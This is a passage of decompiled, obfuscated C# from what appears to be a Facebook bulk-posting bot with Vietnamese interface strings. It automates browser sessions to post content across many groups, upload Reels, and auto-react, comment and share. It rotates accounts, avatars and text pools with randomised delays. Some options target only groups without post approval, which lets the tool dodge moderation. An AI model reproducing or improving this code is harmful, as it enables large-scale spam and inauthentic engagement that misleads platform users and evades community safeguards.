						if (i + 1 >= num7)
						{
							break;
						}
						text2 = method_67(flag17, e594CE, DA9845AA, A52039A4);
						continue;
					}
					return -4;
				}
			}
			if (flag8)
			{
				num6 = 0;
				if (A52039A4.method_3())
				{
					return -2;
				}
				List<string> source = new List<string>();
				if (num5 == 0 || (num5 == 1 && flag9))
				{
					method_123(B8894509, E43BB838 + GClass18.EB2AF72C("Scan group..."));
					source = A52039A4.B79CE921(flag12);
				}
				list = ((!flag12) ? source.Select((string string_0) => string_0).ToList() : source.Where((string string_0) => string_0.Split('|').Last().ToLower() == "false").ToList());
				if (flag13)
				{
					if (flag12)
					{
						list.Sort((string C633A495, string B4B1CC14) => int.Parse(B4B1CC14.Split('|')[B4B1CC14.Split('|').Length - 2]).CompareTo(int.Parse(C633A495.Split('|')[C633A495.Split('|').Length - 2])));
					}
					else
					{
						list.Sort((string string_0, string A9211D1D) => int.Parse(A9211D1D.Split('|').Last()).CompareTo(int.Parse(string_0.Split('|').Last())));
					}
				}
				else
				{
					list = list.OrderBy((string string_0) => Guid.NewGuid()).ToList();
				}
				if (num5 == 1)
				{
					if (flag9)
					{
						source = GClass6.FF1E10BB(list);
						list = source.Where((string string_0) => list_0.Contains(string_0.Split('|')[0])).ToList();
					}
					else
					{
						list = new List<string>(list_0);
						list = list.OrderBy((string string_0) => Guid.NewGuid()).ToList();
					}
				}
				int num13 = E638E032.random_0.Next(minValue2, num4 + 1);
				string text8 = "";
				if (list.Count != 0)
				{
					method_123(B8894509, E43BB838 + GClass18.EB2AF72C("Đang đăng nhóm") + "...");
					int num14 = 0;
					while (num14 < num13)
					{
						while (list.Count != 0)
						{
							text8 = list[0];
							list.Remove(text8);
							text8 = text8.Split('|')[0];
							if (num5 == 1 && flag10)
							{
								lock (dictionary_15)
								{
									if (!dictionary_15[DA9845AA].Contains(text8))
									{
										continue;
									}
									dictionary_15[DA9845AA].Remove(text8);
									goto IL_0e3e;
								}
							}
							goto IL_0e3e;
							IL_0e3e:
							if (flag14)
							{
								lock (dictionary_25[DA9845AA])
								{
									if (dictionary_25[DA9845AA].Contains(text8))
									{
										continue;
									}
									dictionary_25[DA9845AA].Add(text8);
									goto IL_0e9a;
								}
							}
							goto IL_0e9a;
							IL_0e9a:
							if (flag15)
							{
								A52039A4.method_14("https://m.facebook.com/groups/" + text8);
								method_73(B8894509, E43BB838, A52039A4, BD8336B2);
							}
							List<string> second = A52039A4.method_108(text8);
							if (flag12)
							{
								method_123(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng nhóm") + " ({0}/{1}), Scan group...", num6 + 1, num13));
								if (Convert.ToBoolean(A52039A4.RunCodeChrome("CheckGroupKiemDuyet('" + text8 + "')")))
								{
									continue;
								}
							}
							method_123(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng nhóm") + " ({0}/{1})", num6 + 1, num13) + "...");
							while (true)
							{
								if (!flag11)
								{
									A52039A4.method_14("https://mobile.facebook.com/groups/" + text8);
								}
								else
								{
									A52039A4.method_14("https://mbasic.facebook.com/groups/" + text8);
								}
								int num15 = A52039A4.method_122();
								if (num15 == 1)
								{
									continue;
								}
								if (!new List<int> { -3, -2, -1, 2 }.Contains(num15))
								{
									int num16 = A52039A4.C3250D05();
									if (num16 == 1 || num16 == 3)
									{
										if (num16 == 1 && !flag20)
										{
											flag20 = true;
											A52039A4.method_48();
											if (A52039A4.B33FF529() == 1)
											{
												continue;
											}
										}
										(string content, bool isUseBackground, List<string> lstPathImage) tuple3 = method_68(BD8336B2, A52039A4.D21BA33B, text2, DA9845AA);
										var (text9, _, _) = tuple3;
										_ = tuple3.isUseBackground;
										List<string> item2 = tuple3.lstPathImage;
										if (flag18)
										{
											text9 = Regex.Replace(text9, "#\\w+", "").Trim();
										}
										bool flag22 = false;
										switch (num16)
										{
										case 1:
											A52039A4.F13AE93C(300);
											flag22 = A52039A4.E320DE05(1, "", text9, flag3, item2);
											break;
										case 3:
											flag22 = A52039A4.method_101(text9, item2);
											break;
										}
										if (flag22)
										{
											if (flag6 && !flag17)
											{
												GClass6.smethod_67(item2);
											}
											num6++;
											D6AECB1B(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng nhóm") + " ({0}/{1})", num6, num13) + ", đợi {time}s...", fCAC748E, num);
										}
									}
									else
									{
										if (!A52039A4.D70C0BB0(10, new string[4] { "#MRoot>div>div:nth-child(3) [role=\"button\"]", "[data-sigil=\"show_composer touchable\"]", "#MRoot > div > div> div > div > div:nth-child(2)", "#root > div > div > div > div > div:nth-child(2) > div" }))
										{
											break;
										}
										A52039A4.method_40(2.0);
										string text10 = A52039A4.D817272A(10.0, new List<string> { "[data-sigil=\"composer-textarea m-textarea-input\"]", "[data-sigil=\"m-textarea-input composer-textarea\"]" });
										if (!(text10 != ""))
										{
											break;
										}
										if (flag17)
										{
											string text11 = "";
											text11 = File.ReadAllText(text2 + "\\noidung.txt");
											if (flag19)
											{
												text11 = text11 + "\r\n" + text;
											}
											A52039A4.D4AB1315(text10, text11);
											A52039A4.method_40(2.0);
										}
										else if (flag)
										{
											string text12 = "";
											if (flag2)
											{
												lock (F9AD4699)
												{
													if (F9AD4699[DA9845AA].Count > 0)
													{
														text12 = F9AD4699[DA9845AA].smethod_7();
														F9AD4699[DA9845AA].Remove(text12);
													}
												}
											}
											else if (F9AD4699[DA9845AA].Count > 0)
											{
												text12 = F9AD4699[DA9845AA].smethod_7();
											}
											A52039A4.D4AB1315(text10, text12);
											A52039A4.method_40(2.0);
											if (flag3)
											{
												int num17 = A52039A4.F9AC8B01("#structured_composer_form div[aria-label]");
												if (num17 > 0)
												{
													A52039A4.F51C9FAA("#structured_composer_form div[aria-label]|" + E638E032.random_0.Next(1, num17));
													A52039A4.method_41(2, 3);
												}
											}
										}
										List<string> list5 = new List<string>();
										int num18 = 0;
										if (flag17)
										{
											List<string> list6 = GClass6.D32638B4(text2 + "\\image");
											for (int num19 = 0; num19 < list6.Count; num19++)
											{
												if (A52039A4.DF8C060A("#photo_input", list6[num19]))
												{
													num18++;
												}
												A52039A4.method_40(1.0);
											}
										}
										else if (flag4)
										{
											if (flag5)
											{
												string string_4 = GClass23.smethod_0() + "\\avatar\\" + A52039A4.D21BA33B + ".png";
												A52039A4.DF8C060A("#photo_input", string_4);
												A52039A4.method_40(1.0);
												num18++;
											}
											else
											{
												List<string> list7 = new List<string>(B9AB6888[DA9845AA]);
												int num20 = E638E032.random_0.Next(minValue, num2 + 1);
												for (int num21 = 0; num21 < num20; num21++)
												{
													string text13 = "";
													if (flag6)
													{
														lock (B9AB6888[DA9845AA])
														{
															while (string.IsNullOrEmpty(text13) && B9AB6888[DA9845AA].Count != 0)
															{
																text13 = B9AB6888[DA9845AA].OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
																B9AB6888[DA9845AA].Remove(text13);
																if (!File.Exists(text13))
																{
																	text13 = "";
																}
															}
														}
													}
													else
													{
														while (string.IsNullOrEmpty(text13) && list7.Count != 0)
														{
															text13 = list7.OrderBy((string string_0) => Guid.NewGuid()).FirstOrDefault();
															list7.Remove(text13);
															if (!File.Exists(text13))
															{
																B9AB6888[DA9845AA].Remove(text13);
																text13 = "";
															}
														}
													}
													if (text13 != "" && File.Exists(text13))
													{
														list5.Add(text13);
														if (A52039A4.DF8C060A("#photo_input", text13))
														{
															num18++;
														}
														A52039A4.method_40(1.0);
													}
												}
											}
										}
										try
										{
											for (int num22 = 0; num22 < 120; num22++)
											{
												if (Convert.ToInt32(A52039A4.method_16("return (document.querySelectorAll('#structured_composer_form [role=\"presentation\"] img').length+'')").ToString()) >= num18 && A52039A4.F9AC8B01("#structured_composer_form [role=\"presentation\"]>div") == A52039A4.F9AC8B01("#structured_composer_form [role=\"presentation\"] img"))
												{
													break;
												}
												A52039A4.method_40(1.0);
											}
										}
										catch
										{
										}
										for (int num23 = 0; num23 < 10; num23++)
										{
											if (A52039A4.method_16("return (document.querySelector('[data-sigil=\"touchable submit_composer\"]').value)").ToString() != "")
											{
												break;
											}
											A52039A4.method_40(1.0);
										}
										if (!A52039A4.F51C9FAA("#composer-main-view-id > div > div > div:nth-child(3) > div button"))
										{
											break;
										}
										A52039A4.method_41(3, 5);
										for (int num24 = 0; num24 < 60; num24++)
										{
											if (!A52039A4.method_94())
											{
												try
												{
													GClass6.smethod_47(1.0);
													if (!Convert.ToBoolean(A52039A4.method_16("var x='false'; if(document.querySelector('[data-sigil=\"inprogress\"]')!=null) x=(document.querySelector('[data-sigil=\"inprogress\"]').getAttribute('style')=='')+''; return x")))
													{
														break;
													}
												}
												catch
												{
													break;
												}
												continue;
											}
											return -4;
										}
										if (flag6)
										{
											GClass6.smethod_67(list5);
										}
										num6++;
										method_123(B8894509, E43BB838 + string.Format(GClass18.EB2AF72C("Đang đăng nhóm") + " ({0}/{1})", num6, num13) + ", đợi {time}s...", GClass6.F5939B1A(fCAC748E, num));
									}
									break;
								}
								return -1;
							}
							if (!A52039A4.method_94())
							{
								string text14 = A52039A4.method_108(text8).Except(second).FirstOrDefault();
								if (!string.IsNullOrEmpty(text14))
								{
									if (text14.Contains("pending_posts"))
									{
										lock (E638E032.FD11D42C)
										{
											File.AppendAllText("output\\pending_post_" + DateTime.Now.ToString("dd_MM_yyyy") + ".txt", A52039A4.D21BA33B + "|" + text8 + "|" + text14 + Environment.NewLine);
										}
									}
									else
									{
										lock (E638E032.object_0)
										{
											File.AppendAllText("output\\post_" + DateTime.Now.ToString("dd_MM_yyyy") + ".txt", A52039A4.D21BA33B + "|" + text8 + "|" + text14 + Environment.NewLine);
										}
										if (flag16)
										{
											A52039A4.method_14(text14);
											A52039A4.method_40(2.0);
											method_71(B8894509, E43BB838 + GClass18.EB2AF72C("Đang tương tác bài viết "), A52039A4, BD8336B2, DA9845AA);
										}
									}
								}
								num14++;
								goto IL_0da5;
							}
							return -4;
						}
						break;
						IL_0da5:;
					}
				}
			}
		}
		catch
		{
		}
		goto IL_1846;
		IL_1846:
		if (flag20)
		{
			A52039A4.method_49();
		}
		return num6;
	}

	private string method_67(bool bool_6, bool E594CE27, string string_2, A00DA00E a00DA00E_0)
	{
		string text = GClass23.smethod_0() + "\\posts";
		if (bool_6)
		{
			bool flag = false;
			int num = 0;
			while (true)
			{
				string text2;
				if (num < 10)
				{
					text2 = "";
					if (E594CE27)
					{
						lock (dictionary_16[string_2])
						{
							if (dictionary_16[string_2].Count == 0)
							{
								break;
							}
							int index = dictionary_16[string_2].smethod_6();
							text2 = dictionary_16[string_2][index];
							dictionary_16[string_2].RemoveAt(index);
							goto IL_00ba;
						}
					}
					text2 = dictionary_16[string_2].smethod_7();
					goto IL_00ba;
				}
				goto IL_00e7;
				IL_00e7:
				if (!flag)
				{
				}
				break;
				IL_00ba:
				if (!C294EA80(a00DA00E_0, text, text2))
				{
					num++;
					continue;
				}
				flag = true;
				text = text + "\\" + text2;
				goto IL_00e7;
			}
		}
		return text;
	}

	private (string content, bool isUseBackground, List<string> lstPathImage) method_68(GClass8 gclass8_0, string B89795B7, string FFB2A9AD, string B21CD91D)
	{
		bool flag = gclass8_0.method_5("ckbVanBan");
		bool flag2 = gclass8_0.method_5("ckbXoaNoiDung");
		bool item = gclass8_0.method_5("ckbUseBackground");
		bool flag3 = gclass8_0.method_5("ckbAnh");
		int minValue = gclass8_0.method_4("nudSoLuongAnhFrom");
		int num = gclass8_0.method_4("nudSoLuongAnhTo");
		bool flag4 = gclass8_0.method_5("ckbUseAvatar");
		bool flag5 = gclass8_0.method_5("ckbXoaAnh");
		bool flag6 = gclass8_0.method_5("ckbCopyPost");
		bool flag7 = gclass8_0.method_5("ckbThemVaoCuoiNoiDung");
		string text = gclass8_0.method_1("txtNoiDungThemVaoCuoi");
		string text2 = "";
		if (flag6)
		{
			item = false;
			text2 = File.ReadAllText(FFB2A9AD + "\\noidung.txt");
			if (flag7)
			{
				text2 = text2 + "\r\n" + text;
			}
		}
		else if (flag)
		{
			if (flag2)
			{
				lock (F9AD4699)
				{
					if (F9AD4699[B21CD91D].Count > 0)
					{
						int index = F9AD4699[B21CD91D].smethod_6();
						text2 = F9AD4699[B21CD91D][index];
						F9AD4699[B21CD91D].RemoveAt(index);
					}
				}
			}
			else if (F9AD4699[B21CD91D].Count > 0)
			{
				text2 = F9AD4699[B21CD91D].smethod_7();
			}
		}
		List<string> list = new List<string>();
		if (flag6)
		{
			list = GClass6.D32638B4(FFB2A9AD + "\\image");
			try
			{
				list = list.OrderBy(delegate(string D3921C8C)
				{
					string fileNameWithoutExtension = Path.GetFileNameWithoutExtension(D3921C8C);
					return int.Parse(fileNameWithoutExtension);
				}).ToList();
			}
			catch (Exception)
			{
			}
		}
		else if (flag3)
		{
			if (flag4)
			{
				string item2 = GClass23.smethod_0() + "\\avatar\\" + B89795B7 + ".png";
				list.Add(item2);
			}
			else
			{
				List<string> list2 = new List<string>(B9AB6888[B21CD91D]);
				int num2 = E638E032.random_0.Next(minValue, num + 1);
				for (int i = 0; i < num2; i++)
				{
					string text3 = "";
					if (flag5)
					{
						lock (B9AB6888[B21CD91D])
						{
							while (string.IsNullOrEmpty(text3) && B9AB6888[B21CD91D].Count != 0)
							{
								text3 = B9AB6888[B21CD91D].OrderBy((string DE2FC6A1) => Guid.NewGuid()).FirstOrDefault();
								B9AB6888[B21CD91D].Remove(text3);
								if (!File.Exists(text3))
								{
									text3 = "";
								}
							}
						}
					}
					else
					{
						while (string.IsNullOrEmpty(text3) && list2.Count != 0)
						{
							text3 = list2.OrderBy((string C91E1D27) => Guid.NewGuid()).FirstOrDefault();
							list2.Remove(text3);
							if (!File.Exists(text3))
							{
								B9AB6888[B21CD91D].Remove(text3);
								text3 = "";
							}
						}
					}
					if (text3 != "" && File.Exists(text3))
					{
						list.Add(text3);
					}
				}
			}
		}
		return (text2, item, list);
	}

	private void method_69(string F5830F8A)
	{
		string path = GClass23.smethod_0() + "\\output\\LinkReel.txt";
		lock (object_2)
		{
			File.AppendAllText(path, F5830F8A + "\n");
		}
	}

	private int method_70(ref int int_3, int int_4, string A7A7A2B8, A00DA00E a00DA00E_0, GClass8 E78AACBD, string string_2, string string_3)
	{
		if (int_3 < 0)
		{
			int_3 = 0;
		}
		a00DA00E_0.method_48();
		a00DA00E_0.B33FF529();
		int num = E78AACBD.method_4("nudSoLuongFrom", 1);
		int int_5 = E78AACBD.method_4("nudSoLuongTo", 1);
		int fCAC748E = E78AACBD.method_4("nudKhoangCachFrom");
		int e29F = E78AACBD.method_4("nudKhoangCachTo");
		bool flag = E78AACBD.method_5("ckbVanBan");
		bool flag2 = E78AACBD.method_5("ckbXoaNguyenLieuDaDung");
		bool flag3 = E78AACBD.method_5("ckbHashtag");
		List<string> list = E78AACBD.method_3("txtHashtag");
		int num2 = E78AACBD.method_4("nudSoHashtagFrom", 1);
		int int_6 = E78AACBD.method_4("nudSoHashtagTo", 1);
		bool flag4 = E78AACBD.method_5("ckbXoaVideoDaDang");
		string path = E78AACBD.method_1("txtPathAnh");
		int num3 = E78AACBD.method_4("nudTimeOutLoadVideo", 300);
		bool flag5 = E78AACBD.method_5("ckbXuatLinkReel");
		int num4 = 0;
		try
		{
			string text = A7A7A2B8 + GClass18.EB2AF72C("Đang") + " " + string_2 + ": ";
			List<string> list2 = new List<string>();
			new List<string>();
			if (!flag2)
			{
				list2 = GClass6.FF1E10BB(dictionary_19[string_3]);
			}
			int num5 = GClass6.F5939B1A(num, int_5);
			for (int i = 0; i < num5 + 5; i++)
			{
				if (num4 >= num5)
				{
					break;
				}
				method_123(int_4, text + $"({num4 + 1}/{num5})...");
				try
				{
					int num6;
					do
					{
						a00DA00E_0.method_14("https://www.facebook.com/reels/create/?locale=en_US");
						a00DA00E_0.method_40(2.0);
						num6 = a00DA00E_0.method_122();
					}
					while (num6 == 1);
					if (new List<int> { -3, -2, -1, 2 }.Contains(num6))
					{
						return -1;
					}
					int tickCount = Environment.TickCount;
					int num7 = 300;
					while (true)
					{
						string text2 = a00DA00E_0.D817272A(0.0, new List<string> { "form input[type=\"file\"]", "form [aria-label=\"Publish\"]:not([aria-disabled])", "[aria-label=\"Next\"]:not([aria-disabled=\"true\"])" });
						string text3;
						switch (text2)
						{
						case "form input[type=\"file\"]":
						{
							List<string> list3 = (from string_0 in Directory.GetFiles(path)
								where !string_0.EndsWith(".txt")
								select string_0).ToList();
							if (list3.Count == 0)
							{
								break;
							}
							string text4 = "";
							if (list3.Count != 0)
							{
								text4 = list3.OrderBy((string A40DFB9C) => Guid.NewGuid()).FirstOrDefault();
								list3.Remove(text4);
								a00DA00E_0.method_16("HTMLInputElement.prototype.click = function() { if(this.type !== 'file') HTMLElement.prototype.click.call(this); };");
								a00DA00E_0.F51C9FAA("//form//input[@type=\"file\"]/parent::*");
								a00DA00E_0.method_40(1.0);
								a00DA00E_0.D4AB1315(text2, text4);
								a00DA00E_0.method_40(2.0);
								a00DA00E_0.method_29("replace video", 60.0);
								if (flag4)
								{
									GClass6.smethod_66(text4);
								}
								a00DA00E_0.F51C9FAA("[aria-label=\"Next\"]");
								a00DA00E_0.method_40(2.0);
							}
							goto IL_0337;
						}
						default:
							if (a00DA00E_0.D817272A(0.0, new List<string> { "[src=\"/images/comet/empty_states_icons/permissions/permissions_gray_wash.svg\"]", "//*[text()=\"This content isn't available right now\"]" }) != "")
							{
								int_3 = -2;
								break;
							}
							if (!a00DA00E_0.method_28("//form//*[text()=\"Video cannot exceed 60 seconds.\"]"))
							{
								goto IL_0337;
							}
							goto end_IL_01ac;
						case "[aria-label=\"Next\"]:not([aria-disabled=\"true\"])":
							a00DA00E_0.F51C9FAA(text2);
							goto IL_0337;
						case "form [aria-label=\"Publish\"]:not([aria-disabled])":
							{
								if (a00DA00E_0.method_28("form [role=\"textbox\"]") && flag)
								{
									text3 = "";
									if (!flag2)
									{
										if (list2.Count == 0)
										{
											list2 = GClass6.FF1E10BB(dictionary_19[string_3]);
										}
										text3 = list2.OrderBy((string A4AF4CAA) => Guid.NewGuid()).FirstOrDefault();
										list2.Remove(text3);
										goto IL_04eb;
									}
									lock (dictionary_19)
									{
										if (dictionary_19[string_3].Count == 0)
										{
											break;
										}
										int index = dictionary_19[string_3].smethod_6();
										text3 = dictionary_19[string_3][index];
										dictionary_19[string_3].RemoveAt(index);
										goto IL_04eb;
									}
								}
								goto IL_05ae;
							}
							IL_05ae:
							if (!a00DA00E_0.F51C9FAA(text2))
							{
								goto IL_0337;
							}
							a00DA00E_0.method_41(3, 5);
							while (true)
							{
								if (!a00DA00E_0.method_28("[role=\"progressbar\"]>svg"))
								{
									if (!a00DA00E_0.method_28(text2) || a00DA00E_0.method_28("[href=\"/reels/create/\"]"))
									{
										int_3++;
										num4++;
										D6AECB1B(int_4, text + $"({num4}/{num5}), đợi {{time}}s...", fCAC748E, e29F);
										if (flag5)
										{
											a00DA00E_0.method_14("https://www.facebook.com/profile.php?sk=reels_tab");
											string f5830F8A = "https://www.facebook.com" + a00DA00E_0.method_16("return document.querySelector('[href$=\"?s=fb_shorts_tab&stack_idx=0\"]').getAttribute('href')").ToString();
											method_69(f5830F8A);
										}
										break;
									}
									if (a00DA00E_0.method_94())
									{
										return -4;
									}
								}
								if (Environment.TickCount - tickCount <= num3 * 1000)
								{
									a00DA00E_0.method_40(2.0);
									continue;
								}
								break;
							}
							goto end_IL_01ac;
							IL_04eb:
							if (flag3)
							{
								list = E78AACBD.method_3("txtHashtag");
								int num8 = GClass6.F5939B1A(num2, int_6);
								for (int j = 0; j < num8; j++)
								{
									if (list.Count == 0)
									{
										break;
									}
									string text5 = list.OrderBy((string AEB1029D) => Guid.NewGuid()).First();
									list.Remove(text5);
									text3 = text3 + "\n" + text5;
								}
								text3 = text3.Trim();
							}
							if (text3.Trim() != "")
							{
								a00DA00E_0.A38B3714("form [role=\"textbox\"]", text3);
								a00DA00E_0.method_40(1.0);
							}
							goto IL_05ae;
							IL_0337:
							if (Environment.TickCount - tickCount <= num7 * 1000)
							{
								goto IL_034e;
							}
							goto end_IL_01ac;
						}
						break;
						IL_034e:
						a00DA00E_0.method_40(2.0);
					}
					goto IL_0738;
					end_IL_01ac:;
				}
				catch
				{
				}
			}
		}
		catch
		{
		}
		goto IL_0738;
		IL_0738:
		a00DA00E_0.method_49();
		return num4;
	}

	private int method_71(int int_3, string A7AA1101, A00DA00E a00DA00E_0, GClass8 D98B202D, string string_2 = "")
	{
		int fCAC748E = D98B202D.method_4("nudTTBVTimeFrom", 3);
		int e29F = D98B202D.method_4("nudTTBVTimeTo", 3);
		bool flag = D98B202D.method_5("ckbTTBVInteract");
		string text = D98B202D.method_1("TTBVtypeReaction", "0");
		bool flag2 = D98B202D.method_5("ckbTTBVCommentText");
		bool flag3 = D98B202D.method_5("ckbTTBVCommentImage");
		string aF3E8FA = D98B202D.method_1("txtTTBVImagePath");
		bool flag4 = D98B202D.method_5("ckbTTBVShareWall");
		bool flag5 = D98B202D.method_5("ckbTTBVAutoDeleteComment");
		if (GClass6.A634CC94(text.Replace("|", "")))
		{
			List<string> list = new List<string> { "Like", "Love", "Care", "Haha", "Wow", "Sad", "Angry" };
			for (int i = 0; i < list.Count; i++)
			{
				text = text.Replace(i.ToString(), list[i]);
			}
		}
		bool flag6 = false;
		while (true)
		{
			int num = a00DA00E_0.method_122();
			if (num == 1)
			{
				continue;
			}
			if (!new List<int> { -3, -2, -1, 2 }.Contains(num))
			{
				int num2 = a00DA00E_0.C3250D05();
				if (num2 == 1)
				{
					if (!flag6)
					{
						flag6 = true;
						a00DA00E_0.method_48();
						if (a00DA00E_0.B33FF529() == 1)
						{
							continue;
						}
					}
				}
				else
				{
					if (a00DA00E_0.D817272A(5.0, new List<string> { "[data-sigil=\"m-feed-voice-subtitle\"]", "[data-sigil=\"timestamp\"]" }) == "")
					{
						break;
					}
					if (a00DA00E_0.F9AC8B01("[data-sigil=\"m-feed-voice-subtitle\"] > a") > 1)
					{
						a00DA00E_0.F51C9FAA("[data-sigil=\"m-feed-voice-subtitle\"] > a");
						a00DA00E_0.method_40(2.0);
					}
					if (a00DA00E_0.method_28("[data-sigil=\"m-video-play-button playInlineVideo\"]"))
					{
						a00DA00E_0.DC108C3D("[data-sigil=\"m-video-play-button playInlineVideo\"]");
						a00DA00E_0.method_40(2.0);
						a00DA00E_0.method_17("[data-sigil=\"playInlineVideo\"]");
						a00DA00E_0.method_40(1.0);
						a00DA00E_0.method_17("[data-sigil=\"playInlineVideo\"]");
						a00DA00E_0.method_40(1.0);
					}
				}
				D6AECB1B(int_3, A7AA1101 + " Xem bài viết, đơ\u0323i {time}s...", fCAC748E, e29F);
				if (flag)
				{
					method_123(int_3, A7AA1101 + " " + GClass18.EB2AF72C("Tha\u0309 ca\u0309m xu\u0301c") + "...");
					string text2 = text.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7();
					GClass8 gClass = new GClass8();
					gClass.method_6("reaction", text2);
					a00DA00E_0.D79CD009(num2, gClass, 1);
				}
				if (flag2 || flag3)
				{
					string text3 = "";
					GClass8 gClass2 = new GClass8();
					method_123(int_3, A7AA1101 + " Comment...");
					if (flag3)
					{
						string value = GClass6.D32638B4(aF3E8FA).FirstOrDefault();
						if (!string.IsNullOrEmpty(value))
						{
							gClass2.method_6("image", value);
						}
					}
					if (flag2)
					{
						if (flag5)
						{
							lock (dictionary_17)
							{
								if (dictionary_17[string_2].Count > 0)
								{
									text3 = dictionary_17[string_2].smethod_7();
									dictionary_17[string_2].Remove(text3);
								}
							}
						}
						else if (dictionary_17[string_2].Count > 0)
						{
							text3 = dictionary_17[string_2].smethod_7();
						}
						string newValue = GClass7.smethod_1(a00DA00E_0);
						text3 = text3.Replace("[u]", newValue);
					}
					gClass2.method_6("content", text3);
					a00DA00E_0.E9924C9B(num2, gClass2, 1);
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
				}
				if (!flag4)
				{
					break;
				}
				string text4 = "";
				method_123(int_3, A7AA1101 + " Share wall...");
				GClass8 gClass3 = new GClass8();
				gClass3.method_6("content", text4);
				a00DA00E_0.DFB5F58D(num2, gClass3, 1);
				if (!a00DA00E_0.method_94())
				{
					break;
				}
				return -4;
			}
			return -1;
		}
		if (flag6)
		{
			a00DA00E_0.method_49();
		}
		return 0;
	}

	private bool method_72(A00DA00E a00DA00E_0, string string_2 = "")
	{
		string text = "[data-sigil=\"share-popup\"]";
		if (!a00DA00E_0.method_28(text))
		{
			return false;
		}
		a00DA00E_0.method_20(text);
		a00DA00E_0.F51C9FAA(text);
		a00DA00E_0.method_41(1, 2);
		List<string> list = new List<string> { "#share-with-message-button", "[data-sigil=\"privacy-composer-menu\"] :not([data-store*=\"300645083384735\"]).checked", "#share_msg_input", "#share-one-click-button", "#share-post-one-click-button", "#share_submit" };
		if (string_2 == "")
		{
			list.Remove("#share-with-message-button");
			list.Remove("#share_msg_input");
		}
		int tickCount = Environment.TickCount;
		int num = 60;
		while (true)
		{
			string text2 = a00DA00E_0.D817272A(0.0, list);
			switch (text2)
			{
			case "#share-with-message-button":
				a00DA00E_0.F51C9FAA(text2);
				list.Remove(text2);
				goto default;
			default:
				if (Environment.TickCount - tickCount <= num * 1000)
				{
					goto IL_00de;
				}
				return false;
			case "[data-sigil=\"privacy-composer-menu\"] :not([data-store*=\"300645083384735\"]).checked":
				if (a00DA00E_0.F51C9FAA("[data-sigil~=\"privacy-button\"]"))
				{
					a00DA00E_0.method_40(1.0);
					a00DA00E_0.F51C9FAA("[data-sigil=\"privacy-composer-menu\"] [data-store*=\"300645083384735\"]");
					a00DA00E_0.method_40(1.0);
				}
				list.Remove(text2);
				goto default;
			case "#share-one-click-button":
			case "#share-post-one-click-button":
			case "#share_submit":
				a00DA00E_0.F51C9FAA(text2);
				break;
			case "#share_msg_input":
				a00DA00E_0.D4AB1315("#share_msg_input", string_2);
				a00DA00E_0.method_40(2.0);
				a00DA00E_0.F51C9FAA("#share_submit");
				break;
			}
			break;
			IL_00de:
			a00DA00E_0.method_40(1.0);
		}
		return true;
	}

	private void method_73(int BC91723D, string string_2, A00DA00E B1B88E3A, GClass8 gclass8_0)
	{
		string text = gclass8_0.method_1("TTPtypeReaction", "0");
		if (GClass6.A634CC94(text.Replace("|", "")))
		{
			List<string> list = new List<string> { "Like", "Love", "Care", "Haha", "Wow", "Sad", "Angry" };
			for (int i = 0; i < list.Count; i++)
			{
				text = text.Replace(i.ToString(), list[i]);
			}
		}
		GClass8 gClass = new GClass8();
		gClass.method_6("nudSoLuongFrom", gclass8_0.method_4("nudTTPSoLuongFrom"));
		gClass.method_6("nudSoLuongTo", gclass8_0.method_4("nudTTPSoLuongTo"));
		gClass.method_6("nudDelayFrom", gclass8_0.method_4("nudTTPDelayFrom"));
		gClass.method_6("nudDelayTo", gclass8_0.method_4("nudTTPDelayTo"));
		gClass.method_6("ckbInteract", gclass8_0.method_5("ckbTTPInteract"));
		gClass.method_6("typeReaction", text);
		gClass.method_6("ckbComment", gclass8_0.method_5("ckbTTPCommentText"));
		gClass.method_6("txtComment", gclass8_0.method_1("txtTTPComment"));
		gClass.method_6("typeNganCach", gclass8_0.method_4("cbbTTPTuyChonNoiDung"));
		gClass.method_6("ckbSendAnh", gclass8_0.method_5("ckbTTPCommentImage"));
		gClass.method_6("txtAnh", gclass8_0.method_1("txtTTPImagePath"));
		gClass.method_6("ckbShareWall", gclass8_0.method_5("ckbTTPShareWall"));
		F92891B7(BC91723D, string_2, B1B88E3A, gClass, "tương tác");
	}

	private int F7AC3C12(ref int C6B16219, int C6340311, string B09EEA20, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2, string F5A72481)
	{
		C6B16219 = 0;
		int num = gclass8_0.method_4("nudDelayFrom");
		int int_ = gclass8_0.method_4("nudDelayTo");
		List<string> list = gclass8_0.method_3("txtLinkChiaSe");
		int num2 = 2;
		bool flag = gclass8_0.method_5("ckbVanBan");
		bool flag2 = gclass8_0.method_5("ckbTuDongXoaNoiDung");
		bool flag3 = gclass8_0.method_5("ckbTuongTacBaiViet");
		bool flag4 = gclass8_0.method_5("ckbShareBaiLenTuong");
		bool flag5 = gclass8_0.method_5("ckbShareBaiLenNhom");
		int minValue = gclass8_0.method_4("nudCountGroupFrom");
		int num3 = gclass8_0.method_4("nudCountGroupTo");
		int num4 = gclass8_0.method_4("typeShare");
		List<string> list_0 = gclass8_0.method_3("lstNhomTuNhap");
		bool flag6 = gclass8_0.method_5("ckbChiShareNhomDaThamGia");
		bool flag7 = gclass8_0.method_5("ckbOnlyShareNhomKhongKiemDuyet");
		bool flag8 = gclass8_0.method_5("ckbUuTienNhomNhieuThanhVien");
		bool flag9 = gclass8_0.method_5("ckbKhongShareTrung");
		bool flag10 = gclass8_0.method_5("ckbTuongTacNhom");
		bool flag11 = gclass8_0.method_5("ckbShareBaiLenPage");
		int minValue2 = gclass8_0.method_4("nudCountPageFrom");
		int num5 = gclass8_0.method_4("nudCountPageTo");
		if (flag9 && !D5A0B91A.ContainsKey(F5A72481))
		{
			D5A0B91A.Add(F5A72481, new List<string>());
		}
		new List<string>();
		List<string> list2 = new List<string>();
		string text = list[C6340311 % list.Count];
		text = GClass6.C61F4EB9(text);
		string value = Regex.Match(text, "https://(.*?)facebook.com/").Value;
		if (value != "")
		{
			text = text.Replace(value, "https://m.facebook.com/");
		}
		int num6 = 0;
		try
		{
			if (flag3)
			{
				a00DA00E_0.method_14(text);
				a00DA00E_0.method_40(2.0);
				method_71(C6340311, B09EEA20 + GClass18.EB2AF72C("Đang tương tác bài viết "), a00DA00E_0, gclass8_0);
			}
			switch (num2)
			{
			case 0:
			{
				if (flag4)
				{
					method_123(C6340311, B09EEA20 + GClass18.EB2AF72C("Share tường") + "...");
